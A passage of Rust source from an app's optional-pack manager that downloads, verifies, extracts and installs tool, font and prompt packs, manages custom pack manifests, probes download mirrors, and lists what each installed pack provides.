            .cloned()
            .ok_or_else(|| format!("Pack '{}' is not available on {plat_key}.", manifest.name))?;

        let token = {
            let mut map = self.active.lock().unwrap();
            if map.contains_key(id) {
                return Err(format!("Pack '{id}' already has an operation in progress."));
            }
            let t = Arc::new(AtomicBool::new(false));
            map.insert(id.to_string(), t.clone());
            t
        };
        let _guard = ActiveGuard {
            mgr: self,
            id: id.to_string(),
        };

        let emit = |stage: PackStage, fraction: f64, bytes_downloaded: Option<u64>, bytes_total: Option<u64>, msg: Option<String>| {
            on_progress(PackProgressEvent {
                pack_id: id.to_string(),
                stage,
                fraction: fraction.clamp(0.0, 1.0),
                bytes_downloaded,
                bytes_total,
                message: msg,
            });
        };

        let result: Result<PackStatus, String> = async {
            let has_artifacts = !platform_spec.artifacts.is_empty();
            let local_search_dirs = local_pack_search_dirs();
            let local_matches: Vec<Option<(PathBuf, PathBuf)>> = platform_spec
                .artifacts
                .iter()
                .map(|a| resolve_local_pack_archive_in_dirs(&a.filename, &local_search_dirs))
                .collect();
            let all_local = has_artifacts && local_matches.iter().all(Option::is_some);

            let effective_mirror = if !has_artifacts || all_local {
                "global".to_string()
            } else if mirror_preset.eq_ignore_ascii_case("auto") || mirror_preset.is_empty() {
                let probes = self.probe_mirrors().await;
                probes
                    .into_iter()
                    .find(|p| p.recommended)
                    .map(|p| p.preset)
                    .unwrap_or_else(|| "global".into())
            } else {
                mirror_preset.to_ascii_lowercase()
            };

            let packs_root = dirs.packs_dir();
            tokio::fs::create_dir_all(&packs_root).await.map_err(|e| e.to_string())?;
            let dl_dir = packs_root.join(".downloads").join(id);
            if has_artifacts && !all_local {
                tokio::fs::create_dir_all(&dl_dir).await.map_err(|e| e.to_string())?;
            }

            let staging_dir = packs_root.join(format!(".staging-{id}-{}", uuid::Uuid::new_v4()));
            tokio::fs::create_dir_all(&staging_dir).await.map_err(|e| e.to_string())?;
            let mut staging_cleanup = CleanupDir::new(staging_dir.clone());

            let total_bytes: u64 = platform_spec.artifacts.iter().map(|a| a.size).sum();
            let mut completed_bytes: u64 = 0;
            let mut downloaded_files: Vec<(PackArtifact, PathBuf)> = Vec::new();

            if has_artifacts {
                let http = (!all_local).then(build_http_client);

                for (idx, artifact) in platform_spec.artifacts.iter().enumerate() {
                    check_cancelled(&token)?;
                    if let Some((local_archive, local_sidecar)) = &local_matches[idx] {
                        let local_size = tokio::fs::metadata(local_archive)
                            .await
                            .map(|m| m.len())
                            .unwrap_or(artifact.size);
                        let frac = ((idx + 1) as f64 / platform_spec.artifacts.len().max(1) as f64)
                            .clamp(0.0, 1.0);
                        emit(
                            PackStage::Verifying,
                            frac,
                            Some(completed_bytes.saturating_add(local_size)),
                            (total_bytes > 0).then_some(total_bytes.max(completed_bytes.saturating_add(local_size))),
                            Some(format!("Verifying local archive {}...", artifact.filename)),
                        );
                        verify_local_pack_archive(local_archive, local_sidecar, artifact, &token).await?;
                        completed_bytes = completed_bytes.saturating_add(local_size);
                        downloaded_files.push((artifact.clone(), local_archive.clone()));
                        continue;
                    }

                    let http_client = http.as_ref().expect("http client initialized for remote artifacts");
                    let expected_sha256 = resolve_expected_sha256_with_mirror(
                        http_client,
                        &manifest,
                        artifact,
                        &effective_mirror,
                        custom_mirror,
                        &token,
                    )
                    .await?;
                    let urls = candidate_urls(artifact, &effective_mirror, custom_mirror);
                    if urls.is_empty() {
                        return Err(format!("No download URL available for {}", artifact.filename));
                    }
                    let cached = download_artifact_resumable(
                        http_client,
                        &dl_dir,
                        artifact,
                        &expected_sha256,
                        &urls,
                        &token,
                        completed_bytes,
                        total_bytes,
                        idx,
                        platform_spec.artifacts.len(),
                        &on_progress,
                        id,
                    )
                    .await?;
                    completed_bytes = completed_bytes.saturating_add(
                        tokio::fs::metadata(&cached).await.map(|m| m.len()).unwrap_or(artifact.size),
                    );
                    downloaded_files.push((artifact.clone(), cached));
                }
            }

            // Extraction phase (blocking I/O on Tokio blocking pool).
            check_cancelled(&token)?;
            let total_artifacts = downloaded_files.len().max(1);
            for (idx, (artifact, archive_path)) in downloaded_files.into_iter().enumerate() {
                check_cancelled(&token)?;
                let dest = match &artifact.target_subdir {
                    Some(sub) => staging_dir.join(sanitize_rel_path(sub)?),
                    None => staging_dir.clone(),
                };
                let base_frac = idx as f64 / total_artifacts as f64;
                let span = 1.0 / total_artifacts as f64;
                let cb = on_progress.clone();
                let pack_id = id.to_string();
                let tok = token.clone();
                let filename = artifact.filename.clone();
                let format = artifact.format;
                let is_exec_raw = matches!(manifest.kind, PackKind::CliTools | PackKind::Prompt)
                    || manifest
                        .provides
                        .bins
                        .as_ref()
                        .map(|bins| {
                            let stem = filename.trim_end_matches(".exe").trim_end_matches(".EXE");
                            bins.iter().any(|b| b.eq_ignore_ascii_case(stem))
                        })
                        .unwrap_or(false);

                emit(
                    PackStage::Extracting,
                    base_frac,
                    None,
                    None,
                    Some(format!("Extracting {filename}...")),
                );

                tokio::task::spawn_blocking(move || {
                    std::fs::create_dir_all(&dest).map_err(|e| e.to_string())?;
                    let progress = |local_frac: f64| {
                        cb(PackProgressEvent {
                            pack_id: pack_id.clone(),
                            stage: PackStage::Extracting,
                            fraction: (base_frac + local_frac * span).clamp(0.0, 0.99),
                            bytes_downloaded: None,
                            bytes_total: None,
                            message: Some(format!("Extracting {filename}...")),
                        });
                    };
                    match format {
                        PackArchiveFormat::TarZst => extract_tar_zst(&archive_path, &dest, &tok, &progress),
                        PackArchiveFormat::TarGz => extract_tar_gz(&archive_path, &dest, &tok, &progress),
                        PackArchiveFormat::Zip => extract_zip(&archive_path, &dest, &tok, &progress),
                        PackArchiveFormat::Raw => extract_raw(&archive_path, &dest, &filename, is_exec_raw, &tok),
                    }
                })
                .await
                .map_err(|e| format!("Extraction task failed: {e}"))??;
            }

            // Configure phase: normalize layout, materialize bins, run allowlisted post-install steps.
            check_cancelled(&token)?;
            emit(PackStage::Configuring, 0.1, None, None, Some("Configuring pack...".into()));

            let pack_dir = dirs.pack_dir(id);
            let packs_bin_dir = dirs.packs_bin_dir();
            let manifest_clone = manifest.clone();
            let steps = platform_spec.post_install_steps.clone().unwrap_or_default();
            let mirror_for_post = effective_mirror.clone();
            let custom_mirror_owned = custom_mirror.to_string();
            let staging_for_commit = staging_dir.clone();
            let id_owned = id.to_string();
            let use_overlay = (repair_mode || id == "msys2-zsh") && pack_dir.exists();

            let linked_bins = tokio::task::spawn_blocking(move || -> Result<Vec<String>, String> {
                // Flatten optional single `msys64/` top-level directory for msys2-zsh archives.
                if id_owned == "msys2-zsh" {
                    let nested = staging_for_commit.join("msys64");
                    if nested.join("usr/bin/zsh.exe").exists() && !staging_for_commit.join("usr/bin/zsh.exe").exists() {
                        overlay_dir(&nested, &staging_for_commit)?;
                        let _ = std::fs::remove_dir_all(&nested);
                    }
                }

                // Materialize provided binaries into `staging/bin/<exe>` for consistent health checks.
                if let Some(bins) = manifest_clone.provides.bins.as_deref() {
                    materialize_staged_bins(&staging_for_commit, bins)?;
                }

                // Run strictly allowlisted post-install steps on staged files.
                for step in &steps {
                    run_post_install_step(
                        step,
                        &manifest_clone,
                        &staging_for_commit,
                        &mirror_for_post,
                        &custom_mirror_owned,
                    )?;
                }

                // Commit staging -> final pack_dir (overlay for repair/MSYS2 upgrade, atomic swap otherwise).
                if use_overlay {
                    overlay_dir(&staging_for_commit, &pack_dir)?;
                    let _ = std::fs::remove_dir_all(&staging_for_commit);
                } else {
                    atomic_swap_dir(&staging_for_commit, &pack_dir, &id_owned)?;
                }

                // Link/copy provided binaries into `<local>/packs/bin/`.
                let linked = if let Some(bins) = manifest_clone.provides.bins.as_deref() {
                    link_pack_bins(&pack_dir, &packs_bin_dir, bins)?
                } else {
                    Vec::new()
                };

                // Write pack.installed.json receipt atomically.
                let receipt = InstalledReceipt {
                    id: manifest_clone.id.clone(),
                    version: manifest_clone.version.clone(),
                    installed_at: now_iso8601_utc(),
                    installed_at_ms: Some(now_unix_ms()),
                    linked_bins: linked.clone(),
                };
                write_receipt(&pack_dir, &receipt)?;
                Ok(linked)
            })
            .await
            .map_err(|e| format!("Configuration task failed: {e}"))??;

            let _ = linked_bins;
            staging_cleanup.disarm();
            let _ = tokio::fs::remove_dir_all(&dl_dir).await;
            crate::shell::forget_detected();

            emit(PackStage::Done, 1.0, None, None, Some("Installed".into()));
            self.status_for(dirs, id)
        }
        .await;

        match result {
            Ok(status) => Ok(status),
            Err(err) => {
                if token.load(Ordering::SeqCst) {
                    emit(PackStage::Cancelled, 0.0, None, None, Some("Cancelled".into()));
                } else {
                    emit(PackStage::Error, 0.0, None, None, Some(err.clone()));
                }
                Err(err)
            }
        }
    }

    pub async fn uninstall(&self, dirs: &Dirs, id: &str) -> Result<PackStatus, String> {
        {
            let map = self.active.lock().unwrap();
            if map.contains_key(id) {
                return Err(format!("Pack '{id}' is currently installing; cancel it before uninstalling."));
            }
        }
        let manifest = self
            .all_manifests(dirs)
            .into_iter()
            .find(|m| m.id == id)
            .ok_or_else(|| format!("Unknown pack: {id}"))?;
        let pack_dir = dirs.pack_dir(id);
        let packs_bin = dirs.packs_bin_dir();

        remove_pack_files(&pack_dir, &packs_bin, manifest.provides.bins.as_deref()).await?;
        let _ = tokio::fs::remove_dir_all(dirs.packs_dir().join(".downloads").join(id)).await;
        crate::shell::forget_detected();
        Ok(self.build_status(dirs, manifest))
    }

    pub async fn add_custom(&self, dirs: &Dirs, source: &str) -> Result<PackStatus, String> {
        let src = source.trim();
        if src.is_empty() {
            return Err("Manifest path or URL cannot be empty.".into());
        }

        let raw_json = if src.starts_with("https://") {
            if !is_allowed_artifact_url(src) {
                return Err("Custom pack URL must be a public https:// address.".into());
            }
            let client = reqwest::Client::builder()
                .user_agent(format!("byndery/{}", env!("CARGO_PKG_VERSION")))
                .redirect(safe_redirect_policy())
                .timeout(Duration::from_secs(15))
                .build()
                .map_err(|e| e.to_string())?;
            let resp = client.get(src).send().await.map_err(|e| format!("Failed to fetch manifest: {e}"))?;
            if !resp.status().is_success() {
                return Err(format!("Failed to fetch manifest: HTTP {}", resp.status()));
            }
            let bytes = resp.bytes().await.map_err(|e| format!("Failed to read manifest response: {e}"))?;
            if bytes.len() > MAX_CUSTOM_MANIFEST_BYTES {
                return Err("Custom pack manifest exceeds 1 MiB size limit.".into());
            }
            String::from_utf8(bytes.to_vec()).map_err(|_| "Custom pack manifest is not valid UTF-8.".to_string())?
        } else if src.starts_with("http://") {
            return Err("Custom pack URLs must use https://.".into());
        } else {
            let path = Path::new(src);
            let meta = tokio::fs::metadata(path)
                .await
                .map_err(|e| format!("Could not open manifest file '{}': {e}", path.display()))?;
            if meta.len() as usize > MAX_CUSTOM_MANIFEST_BYTES {
                return Err("Custom pack manifest exceeds 1 MiB size limit.".into());
            }
            tokio::fs::read_to_string(path)
                .await
                .map_err(|e| format!("Could not read manifest file '{}': {e}", path.display()))?
        };

        let mut manifest: PackManifest =
            serde_json::from_str(&raw_json).map_err(|e| format!("Invalid pack manifest JSON: {e}"))?;
        manifest.official = false;

        if official_catalog().iter().any(|m| m.id == manifest.id) {
            return Err(format!("Pack id '{}' is reserved by an official pack.", manifest.id));
        }
        validate_manifest(&manifest)?;

        let mut custom = load_custom_manifests(dirs);
        custom.retain(|m| m.id != manifest.id);
        custom.push(manifest.clone());
        save_custom_manifests(dirs, &custom)?;

        Ok(self.build_status(dirs, manifest))
    }

    pub fn remove_custom(&self, dirs: &Dirs, id: &str) -> Result<(), String> {
        if official_catalog().iter().any(|m| m.id == id) {
            return Err(format!("Cannot remove official pack '{id}' from the catalog."));
        }
        {
            let map = self.active.lock().unwrap();
            if map.contains_key(id) {
                return Err(format!("Pack '{id}' is currently installing; cancel it first."));
            }
        }
        let mut custom = load_custom_manifests(dirs);
        let before = custom.len();
        let removed_bins: Option<Vec<String>> = custom
            .iter()
            .find(|m| m.id == id)
            .and_then(|m| m.provides.bins.clone());
        custom.retain(|m| m.id != id);
        if custom.len() == before {
            return Err(format!("Custom pack '{id}' was not found."));
        }
        save_custom_manifests(dirs, &custom)?;

        // Clean up any installed files and linked bins belonging to the removed custom pack.
        let pack_dir = dirs.pack_dir(id);
        if pack_dir.exists() {
            unlink_pack_bins(&pack_dir, &dirs.packs_bin_dir(), removed_bins.as_deref());
            let _ = std::fs::remove_dir_all(&pack_dir);
            crate::shell::forget_detected();
        }
        Ok(())
    }

    /// Probes global (GitHub) and China (ghfast.top download proxy, with Tsinghua TUNA
    /// fallback) endpoints with a 3s timeout and marks the faster reachable mirror
    /// `recommended: true`.
    pub async fn probe_mirrors(&self) -> Vec<MirrorProbeResult> {
        let client = reqwest::Client::builder()
            .user_agent(format!("byndery/{}", env!("CARGO_PKG_VERSION")))
            .redirect(safe_redirect_policy())
            .timeout(Duration::from_secs(3))
            .build()
            .unwrap_or_else(|_| reqwest::Client::new());

        let (global_ms, china_ms) = tokio::join!(
            head_latency_ms(&client, "https://github.com/robots.txt"),
            async {
                match head_latency_ms(&client, "https://ghfast.top/https://github.com/robots.txt").await {
                    Some(ms) => Some(ms),
                    None => head_latency_ms(&client, "https://mirrors.tuna.tsinghua.edu.cn/").await,
                }
            },
        );

        let (rec_global, rec_china) = match (global_ms, china_ms) {
            (Some(g), Some(c)) => (g <= c, c < g),
            (Some(_), None) => (true, false),
            (None, Some(_)) => (false, true),
            (None, None) => (false, false),
        };

        vec![
            MirrorProbeResult {
                preset: "global".into(),
                latency_ms: global_ms,
                recommended: rec_global,
            },
            MirrorProbeResult {
                preset: "china".into(),
                latency_ms: china_ms,
                recommended: rec_china,
            },
        ]
    }
}

async fn head_latency_ms(client: &reqwest::Client, url: &str) -> Option<u64> {
    let start = Instant::now();
    let resp = client.head(url).send().await.ok()?;
    if resp.status().as_u16() < 500 {
        Some(start.elapsed().as_millis() as u64)
    } else {
        None
    }
}

// ---------------------------------------------------------------------------
// Custom catalog persistence & receipt helpers
// ---------------------------------------------------------------------------

fn load_custom_manifests(dirs: &Dirs) -> Vec<PackManifest> {
    let path = dirs.custom_packs_file();
    let Ok(text) = std::fs::read_to_string(&path) else {
        return Vec::new();
    };
    serde_json::from_str::<Vec<PackManifest>>(&text).unwrap_or_default()
}

fn save_custom_manifests(dirs: &Dirs, list: &[PackManifest]) -> Result<(), String> {
    let path = dirs.custom_packs_file();
    if let Some(parent) = path.parent() {
        std::fs::create_dir_all(parent).map_err(|e| e.to_string())?;
    }
    let body = serde_json::to_string_pretty(list).map_err(|e| e.to_string())?;
    atomic_write_file(&path, body.as_bytes())
}

fn read_receipt(pack_dir: &Path) -> Option<InstalledReceipt> {
    let text = std::fs::read_to_string(pack_dir.join(RECEIPT_FILE)).ok()?;
    serde_json::from_str(&text).ok()
}

fn write_receipt(pack_dir: &Path, receipt: &InstalledReceipt) -> Result<(), String> {
    let body = serde_json::to_string_pretty(receipt).map_err(|e| e.to_string())?;
    atomic_write_file(&pack_dir.join(RECEIPT_FILE), body.as_bytes())
}

fn atomic_write_file(dest: &Path, bytes: &[u8]) -> Result<(), String> {
    use std::io::Write;
    let tmp = dest.with_extension(format!("tmp-{}", uuid::Uuid::new_v4()));
    let write_res = (|| -> std::io::Result<()> {
        let mut f = std::fs::File::create(&tmp)?;
        f.write_all(bytes)?;
        f.sync_all()?;
        Ok(())
    })();
    if let Err(e) = write_res {
        let _ = std::fs::remove_file(&tmp);
        return Err(e.to_string());
    }
    if cfg!(windows) && dest.exists() {
        clear_readonly(dest);
    }
    // Atomic replacement via retry loop without unlinking `dest` first so AV locks
    // never leave a missing `pack.installed.json` receipt.
    crate::settings::rename_with_retry(&tmp, dest).map_err(|e| {
        let _ = std::fs::remove_file(&tmp);
        e.to_string()
    })
}

fn dir_size_bytes(root: &Path) -> u64 {
    type DirSizeEntry = (Option<i64>, Instant, u64);
    static SIZE_CACHE: OnceLock<Mutex<HashMap<PathBuf, DirSizeEntry>>> = OnceLock::new();
    let cache = SIZE_CACHE.get_or_init(|| Mutex::new(HashMap::new()));
    let key = root.to_path_buf();
    let stamp = receipt_mtime_ms(root);
    {
        let guard = cache.lock().unwrap();
        if let Some((cached_stamp, at, bytes)) = guard.get(&key) {
            if *cached_stamp == stamp && at.elapsed() < Duration::from_secs(60) {
                return *bytes;
            }
        }
    }

    fn walk(dir: &Path, total: &mut u64, remaining_entries: &mut usize) {
        let Ok(rd) = std::fs::read_dir(dir) else { return };
        for entry in rd.flatten() {
            if *remaining_entries == 0 {
                return;
            }
            *remaining_entries -= 1;
            let p = entry.path();
            let Ok(meta) = std::fs::symlink_metadata(&p) else { continue };
            let ft = meta.file_type();
            if ft.is_symlink() {
                continue;
            }
            if ft.is_dir() {
                walk(&p, total, remaining_entries);
            } else if ft.is_file() {
                *total = total.saturating_add(meta.len());
            }
        }
    }
    let mut total = 0u64;
    let mut budget = 100_000usize;
    walk(root, &mut total, &mut budget);

    cache
        .lock()
        .unwrap()
        .insert(key, (stamp, Instant::now(), total));
    total
}

fn receipt_mtime_ms(pack_dir: &Path) -> Option<i64> {
    std::fs::metadata(pack_dir.join(RECEIPT_FILE))
        .ok()
        .and_then(|m| m.modified().ok())
        .and_then(|t| t.duration_since(UNIX_EPOCH).ok())
        .map(|d| d.as_millis() as i64)
}

fn is_font_file_path(path: &Path) -> bool {
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();
    matches!(ext.as_str(), "ttf" | "otf" | "ttc" | "otc" | "woff" | "woff2")
}

/// Walks actual verified files on disk for an installed pack so Settings > Optional
/// Packs can accurately display everything added and where it lives.
fn collect_installed_items(
    dirs: &Dirs,
    manifest: &PackManifest,
    pack_dir: &Path,
    receipt: Option<&InstalledReceipt>,
    healthy: bool,
    overrides: &HashMap<String, String>,
) -> Vec<PackInstalledItem> {
    let mut items: Vec<PackInstalledItem> = Vec::new();
    let packs_bin_dir = dirs.packs_bin_dir();

    // 1. Profiles
    if let Some(profiles) = &manifest.provides.profiles {
        for prof in profiles {
            if manifest.id == "msys2-zsh" {
                let zsh_exe = pack_dir.join("usr").join("bin").join("zsh.exe");
                items.push(PackInstalledItem {
                    kind: "profile".into(),
                    label: "zsh (MSYS2 Pack)".into(),
                    detail: Some("UCRT64 MSYS2 shell with zsh, git, and pacman".into()),
                    path: Some(normalize_path(&zsh_exe)),
                    active: Some(zsh_exe.is_file()),
                });
            } else if manifest.id == "clink" {
                let lua = pack_dir.join("scripts").join("byndery_osc.lua");
                let bat = pack_dir.join("clink.bat");
                let active = bat.is_file() && lua.is_file();
                items.push(PackInstalledItem {
                    kind: "profile".into(),
                    label: "Command Prompt + Clink".into(),
                    detail: Some("Readline editing, history search, and OSC 133/7".into()),
                    path: Some(normalize_path(&bat)),
                    active: Some(active),
                });
            } else {
                items.push(PackInstalledItem {
                    kind: "profile".into(),
                    label: prof.clone(),
                    detail: Some("Terminal profile".into()),
                    path: Some(normalize_path(pack_dir)),
                    active: Some(healthy),
                });
            }
        }
    }

    // 2. CLI binaries (verified in packs/bin and/or pack_dir)
    let mut bin_names: Vec<String> = Vec::new();
    let mut seen_bins: HashSet<String> = HashSet::new();
    if let Some(bins) = &manifest.provides.bins {
        for b in bins {
            let key = b.trim_end_matches(".exe").to_ascii_lowercase();
            if seen_bins.insert(key) {
                bin_names.push(b.clone());
            }
        }
    }
    if let Some(rec) = receipt {
        for linked in &rec.linked_bins {
            let stem = linked
                .trim_end_matches(".exe")
                .trim_end_matches(".EXE")
                .to_string();
            if seen_bins.insert(stem.to_ascii_lowercase()) {
                bin_names.push(stem);
            }
        }
    }
    for bin in bin_names {
        let exe = exe_name(&bin);
        let linked_path = packs_bin_dir.join(&exe);
        let linked_ok = linked_path.is_file();
        let pack_bin = find_binary_in_dir(pack_dir, &exe, 3);
        let actual_path = if linked_ok {
            Some(normalize_path(&linked_path))
        } else {
            pack_bin.as_ref().map(|p| normalize_path(p))
        };
        if actual_path.is_some() {
            let detail = if linked_ok {
                "Linked in packs/bin (on terminal PATH)".to_string()
            } else {
                "Present in pack directory".to_string()
            };
            items.push(PackInstalledItem {
                kind: "bin".into(),
                label: bin,
                detail: Some(detail),
                path: actual_path,
                active: Some(linked_ok),
            });
        }
    }

    // 3. Fonts (group verified font files per family; also scan fonts/ for custom packs)
    let mut accounted_font_files: HashSet<String> = HashSet::new();
    if let Some(fonts) = &manifest.provides.fonts {
        let mut by_family: BTreeMap<String, (usize, usize, Option<PathBuf>)> = BTreeMap::new();
        for f in fonts {
            let candidate = pack_dir.join(&f.file);
            let exists = candidate.is_file();
            if exists {
                accounted_font_files.insert(normalize_path(&candidate).to_ascii_lowercase());
            }
            let entry = by_family.entry(f.family.clone()).or_insert((0, 0, None));
            entry.1 += 1;
            if exists {
                entry.0 += 1;
                if entry.2.is_none() {
                    entry.2 = Some(candidate);
                }
            }
        }
        for (family, (verified, declared, first_path)) in by_family {
            let fonts_dir = pack_dir.join("fonts");
            let total_in_dir = if fonts_dir.is_dir() {
                std::fs::read_dir(&fonts_dir)
                    .ok()
                    .map(|rd| rd.flatten().filter(|e| is_font_file_path(&e.path())).count())
                    .unwrap_or(verified)
            } else {
                verified
            };
            let count = total_in_dir.max(verified);
            let detail = if count == 1 {
                "1 font file ready in terminals".to_string()
            } else if count > 1 {
                format!("{count} font files ({verified}/{declared} core weights verified)")
            } else {
                "Font files missing".to_string()
            };
            let display_path = if fonts_dir.is_dir() {
                normalize_path(&fonts_dir)
            } else {
                first_path
                    .map(|p| normalize_path(&p))
                    .unwrap_or_else(|| normalize_path(pack_dir))
            };
            items.push(PackInstalledItem {
                kind: "font".into(),
                label: family,
                detail: Some(detail),
                path: Some(display_path),
                active: Some(verified > 0 || count > 0),
            });
        }
    } else if manifest.kind == PackKind::Font {
        // Custom font pack without explicit provides.fonts: scan fonts/ and pack_dir.
        let mut discovered = Vec::new();
        for dir in [pack_dir.join("fonts"), pack_dir.to_path_buf()] {
            if let Ok(rd) = std::fs::read_dir(&dir) {
                for entry in rd.flatten() {
                    let p = entry.path();
                    if p.is_file() && is_font_file_path(&p) {
                        let key = normalize_path(&p).to_ascii_lowercase();
                        if accounted_font_files.insert(key) {
                            discovered.push(p);
                        }
                    }
                }
            }
        }
        discovered.sort();
        if !discovered.is_empty() {
            let label = manifest.name.clone();
            let detail = format!("{} font file(s)", discovered.len());
            items.push(PackInstalledItem {
                kind: "font".into(),
                label,
                detail: Some(detail),
                path: Some(normalize_path(
                    discovered[0].parent().unwrap_or(pack_dir),
                )),
                active: Some(true),
            });
        }
    }

    // 4. Prompt engines
    if let Some(prompt) = &manifest.provides.prompt {
        match prompt.as_str() {
            "starship" => {
                let exe = exe_name("starship");
                let bin = packs_bin_dir
                    .join(&exe)
                    .is_file()
                    .then(|| packs_bin_dir.join(&exe))
                    .or_else(|| find_binary_in_dir(pack_dir, &exe, 2));
                items.push(PackInstalledItem {
                    kind: "prompt".into(),
                    label: "Starship Prompt".into(),
                    detail: Some("Cross-shell prompt for zsh, bash, PowerShell & cmd+Clink".into()),
                    path: bin.as_ref().map(|p| normalize_path(p)),
                    active: Some(bin.is_some()),
                });
            }
            "p10k" => {
                let theme = [
                    pack_dir.join("powerlevel10k").join("powerlevel10k.zsh-theme"),
                    pack_dir.join("powerlevel10k.zsh-theme"),
                ]
                .into_iter()
                .find(|p| p.is_file());
                let has_gitstatus = pack_dir.join("gitstatus").is_dir();
                let detail = if has_gitstatus {
                    "Zsh prompt theme + gitstatusd".to_string()
                } else {
                    "Zsh prompt theme".to_string()
                };
                items.push(PackInstalledItem {
                    kind: "prompt".into(),
                    label: "Powerlevel10k".into(),
                    detail: Some(detail),
                    path: theme.as_ref().map(|p| normalize_path(p)),
                    active: Some(theme.is_some()),
                });
            }
            other => {
                items.push(PackInstalledItem {
                    kind: "prompt".into(),
                    label: other.to_string(),
                    detail: Some("Prompt engine".into()),
                    path: Some(normalize_path(pack_dir)),
                    active: Some(healthy),
                });
            }
        }
    }

    // 5. Zsh plugins
    if manifest.provides.zsh_plugins == Some(true) || pack_dir.join("zsh-plugins").is_dir() {
        let plugins_dir = pack_dir.join("zsh-plugins");
        if let Ok(rd) = std::fs::read_dir(&plugins_dir) {
            let mut plugin_entries: Vec<(String, PathBuf)> = rd
                .flatten()
                .filter_map(|e| {
                    let p = e.path();
                    let name = e.file_name().to_string_lossy().into_owned();
                    if name.starts_with('.') {
                        return None;
                    }
                    (p.is_dir() || p.is_file()).then_some((name, p))
                })
                .collect();
            plugin_entries.sort_by(|a, b| a.0.cmp(&b.0));
            for (name, p) in plugin_entries {
                items.push(PackInstalledItem {
                    kind: "plugin".into(),
                    label: name,
                    detail: Some("Zsh plugin".into()),
                    path: Some(normalize_path(&p)),
                    active: Some(true),
                });
            }
        }
    }

    // 6. Theme bundles
    if manifest.kind == PackKind::ThemeBundle || pack_dir.join("themes").is_dir() {
        let mut theme_files: Vec<PathBuf> = Vec::new();
        for dir in [pack_dir.join("themes"), pack_dir.to_path_buf()] {
            if let Ok(rd) = std::fs::read_dir(&dir) {
                for e in rd.flatten() {
                    let p = e.path();
                    let name = e.file_name().to_string_lossy().into_owned();
                    if p.is_file()
                        && name.to_ascii_lowercase().ends_with(".json")
                        && !name.eq_ignore_ascii_case(RECEIPT_FILE)
                    {
                        theme_files.push(p);
                    }
                }
            }
        }
        theme_files.sort();
        for p in theme_files {
            let label = p
                .file_stem()
                .and_then(|s| s.to_str())
                .unwrap_or("Theme")
                .to_string();
            items.push(PackInstalledItem {
                kind: "theme".into(),
                label,
                detail: Some("Color scheme definition".into()),
                path: Some(normalize_path(&p)),
                active: Some(true),
            });
        }
    }

    // 7. Declarative language grammars
    if let Some(grammars) = &manifest.provides.grammars {
        let canon_root = std::fs::canonicalize(pack_dir).ok();
        for g in grammars {
            let safe_path = sanitize_rel_path(&g.grammar_file).ok().and_then(|rel| {
                let p = verify_pack_path_no_symlink(pack_dir, &rel).ok()?;
                let root = canon_root.as_deref()?;
                is_safe_file_inside_root(root, &p).then_some(p)
            });
            let mut tags: Vec<String> = g.extensions.iter().map(|e| format!(".{e}")).collect();
            if let Some(names) = &g.filenames {
                for n in names.iter().take(2) {
                    tags.push(n.clone());
                }
            }
            let detail = if safe_path.is_some() {
                if tags.is_empty() {
                    "Declarative syntax grammar".to_string()
                } else {
                    format!("Syntax grammar ({})", tags.join(", "))
                }
            } else {
                format!("Missing grammar file ({})", g.grammar_file)
            };
            items.push(PackInstalledItem {
                kind: "grammar".into(),
                label: g.name.clone(),
                detail: Some(detail),
                path: safe_path.as_ref().map(|p| normalize_path(p)),
                active: Some(safe_path.is_some()),
            });
        }
    }

    // 8. Language Server Protocol (LSP) definitions
    if let Some(lsps) = &manifest.provides.lsp {
        let config_path = pack_dir.join(LSP_CONFIG_FILE);
        for l in lsps {
            let override_bin = overrides
                .get(&manifest.id)
                .or_else(|| overrides.get(&l.command))
                .map(|raw| raw.trim())
                .filter(|raw| !raw.is_empty())
                .and_then(|raw| {
                    let expanded = if let Some(rest) = raw.strip_prefix("~/").or_else(|| raw.strip_prefix("~\\")) {
                        PathBuf::from(crate::paths::home()).join(rest)
                    } else {
                        crate::paths::native(raw)
                    };
                    if expanded.is_file() {
                        Some(expanded)
                    } else {
                        resolve_pack_tool_bin(pack_dir, &packs_bin_dir, raw)
                    }
                });
            let resolved =
                override_bin.or_else(|| resolve_pack_tool_bin(pack_dir, &packs_bin_dir, &l.command));
            let langs = l.language_ids.join(", ");
            let detail = if resolved.is_some() {
                format!("{} ({langs})", l.command)
            } else if let Some(cmd) = &l.install_command {
                format!("Server '{}' not found — install: {cmd}", l.command)
            } else {
                format!("Server '{}' not found on PATH ({langs})", l.command)
            };
            let display_path = resolved
                .as_ref()
                .map(|p| normalize_path(p))
                .or_else(|| config_path.is_file().then(|| normalize_path(&config_path)));
            items.push(PackInstalledItem {
                kind: "lsp".into(),
                label: l.name.clone(),
                detail: Some(detail),
                path: display_path,
                active: Some(resolved.is_some()),
            });
        }
    }

    // 9. External linters
    if let Some(linters) = &manifest.provides.linters {
        for l in linters {
            let resolved = resolve_pack_tool_bin(pack_dir, &packs_bin_dir, &l.command);
            let langs = l.language_ids.join(", ");
            let detail = if resolved.is_some() {
                format!("{} ({langs}) — Found on PATH", l.command)
            } else {
                format!("{} ({langs}) — Not found on PATH", l.command)
            };
            items.push(PackInstalledItem {
                kind: "linter".into(),
                label: l.name.clone(),
                detail: Some(detail),
                path: resolved.as_ref().map(|p| normalize_path(p)),
                active: None,
            });
        }
    }

    // 9b. Optional Office editor engines
    if let Some(eng) = &manifest.provides.editor_engine {
        let canon_root = std::fs::canonicalize(pack_dir).ok();
        let safe_entry = sanitize_rel_path(&eng.entry_html).ok().and_then(|rel| {
            let p = verify_pack_path_no_symlink(pack_dir, &rel).ok()?;
            let root = canon_root.as_deref()?;
            is_safe_file_inside_root(root, &p).then_some(p)
        });
        let exts: Vec<String> = eng.extensions.iter().map(|e| format!(".{e}")).collect();
        let detail = if safe_entry.is_some() {
            format!("{} editor ({})", eng.family, exts.join(", "))
        } else {
            format!("Missing entry file ({})", eng.entry_html)
        };
        items.push(PackInstalledItem {
            kind: "editor-engine".into(),
            label: eng.name.clone(),
            detail: Some(detail),
            path: safe_entry.as_ref().map(|p| normalize_path(p)),
            active: Some(safe_entry.is_some()),
        });
    }

    // 10. Generic fallback for custom packs with no structured items above
    if items.is_empty() {
        if let Some(checks) = &manifest.health_check {
            for rel in checks {
                let exact = pack_dir.join(rel);
                let found = if exact.exists() {
                    Some(exact)
                } else if cfg!(windows) && !rel.to_ascii_lowercase().ends_with(".exe") {
                    let exe_p = pack_dir.join(format!("{rel}.exe"));
                    exe_p.exists().then_some(exe_p)
                } else {
                    None
                };
                items.push(PackInstalledItem {
                    kind: "file".into(),
                    label: rel.clone(),
